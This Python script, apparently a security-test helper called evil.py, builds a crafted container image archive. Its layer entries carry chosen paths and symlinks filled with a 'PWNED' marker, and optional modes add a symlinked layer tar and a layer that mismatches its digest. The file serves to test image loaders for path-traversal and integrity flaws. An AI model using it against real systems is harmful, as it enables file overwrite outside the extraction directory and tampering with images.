# Writes the file of an image called evil:1, whose layer has these names in it: `NAME`, or `NAME=>LINK`.
# Usage: evil.py FILE NAME...
# With OLD=1, as Docker wrote them before version 25, and with OLD=2 with a layer that is not its own.
import io,os,sys,tarfile,json,hashlib
def t(files):
    b=io.BytesIO(); a=tarfile.open(fileobj=b,mode="w",format=tarfile.GNU_FORMAT)
    for n,c,l in files:
        i=tarfile.TarInfo(n.rstrip("/"))
        if n.endswith("/"): i.type=tarfile.DIRTYPE; i.mode=0o755; a.addfile(i); continue
        if l is not None: i.type=tarfile.SYMTYPE; i.linkname=l; a.addfile(i)
        else: i.size=len(c); a.addfile(i,io.BytesIO(c))
    a.close(); return b.getvalue()
blobs=[]
def blob(b,kind):
    h=hashlib.sha256(b).hexdigest(); blobs.append(("blobs/sha256/"+h,b,None)); return {"mediaType":"application/vnd.oci.image."+kind,"digest":"sha256:"+h,"size":len(b)}
files=[("d/",b"",None),("d/ok",b"ok",None)]
for a in sys.argv[2:]:
    n,_,l=a.partition("=>"); files.append((n,b"PWNED",l or None))
layer=blob(t(files),"layer.v1.tar")
cfg=blob(json.dumps({"architecture":"amd64","os":"linux","config":{},"rootfs":{"type":"layers","diff_ids":[layer["digest"]]}}).encode(),"config.v1+json")
old=os.environ.get("OLD")
if old:
    ((_,l,_),(_,c,_))=blobs; name=cfg["digest"][7:]+".json"
    if old=="2": l=t([("d/",b"",None),("d/ok",b"changed",None)])
    order=[{"Config":name,"RepoTags":["evil:1"],"Layers":["b/layer.tar"]}]
    open(sys.argv[1],"wb").write(t([("b/",b"",None),("b/VERSION",b"1.0",None),("b/layer.tar",b"","../a/layer.tar"),("a/layer.tar",l,None),(name,c,None),("manifest.json",json.dumps(order).encode(),None)])); sys.exit()
man=blob(json.dumps({"schemaVersion":2,"mediaType":"application/vnd.oci.image.manifest.v1+json","config":cfg,"layers":[layer]}).encode(),"manifest.v1+json")
man["annotations"]={"org.opencontainers.image.ref.name":"1","io.containerd.image.name":"docker.io/library/evil:1"}
open(sys.argv[1],"wb").write(t([("oci-layout",b'{"imageLayoutVersion":"1.0.0"}',None)]+blobs+[("index.json",json.dumps({"schemaVersion":2,"manifests":[man]}).encode(),None)]))
